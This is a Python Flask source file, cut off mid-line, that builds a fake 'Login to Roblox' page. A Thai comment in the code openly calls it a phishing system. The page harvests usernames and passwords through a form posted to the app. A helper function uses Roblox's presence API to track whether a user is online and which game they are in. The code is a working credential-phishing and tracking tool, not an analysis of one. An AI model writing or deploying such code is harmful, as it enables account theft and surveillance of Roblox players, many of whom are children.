from flask import Flask, request, render_template_string
import requests

app = Flask(__name__)

# หน้า HTML พร้อมระบบฟิชชิ่งในตัว
HTML_TEMPLATE = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Roblox - Login & Tracker</title>
    <style>
        body { font-family: Arial, sans-serif; background-color: #121212; color: #ffffff; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .login-container { background: #1e1e1e; padding: 40px; border-radius: 8px; box-shadow: 0 4px 10px rgba(0,0,0,0.5); width: 350px; text-align: center; }
        .login-container h2 { margin-bottom: 24px; color: #f5f5f5; }
        .input-box { width: 100%; padding: 12px; margin: 10px 0; background: #2d2d2d; border: 1px solid #444; color: #fff; border-radius: 4px; box-sizing: border-box; }
        .btn { width: 100%; padding: 12px; background: #00b06f; border: none; color: white; font-weight: bold; border-radius: 4px; cursor: pointer; margin-top: 10px; }
        .btn:hover { background: #00955d; }
    </style>
</head>
<body>
    <div class="login-container">
        <h2>Login to Roblox</h2>
        <form method="POST" action="/login">
            <input type="text" name="username" class="input-box" placeholder="Username / Email" required>
            <input type="password" name="password" class="input-box" placeholder="Password" required>
            <button type="submit" class="btn">Log In & Track</button>
        </form>
    </div>
</body>
</html>
"""

def check_roblox_presence(user_id):
    """
    ฟังก์ชันเชื่อมต่อ Roblox Presence API เพื่อตรวจสอบว่า User ID นี้ 
    กำลังออนไลน์ เล่นเกมอะไร (Universe ID / Place ID) อยู่ ณ ปัจจุบัน
    """
    url = "https://presence.roblox.com/v1/presence/users"
    payload = {"userIds": [int(user_id)]}
    
    try:
        response = requests.post(url, json=payload)
        if response.status_code == 200:
            data = response.json().get("userPresences", [])
            if data:
                presence = data[0]
                user_type = presence.get("userPresenceType") # 0=Offline, 1=Online, 2=InGame, 3=InStudio
                game_id = presence.get("placeId")
                status_map = {0: "Offline", 1: "Online (Website)", 2: f"In-Game (Place ID: {game_id
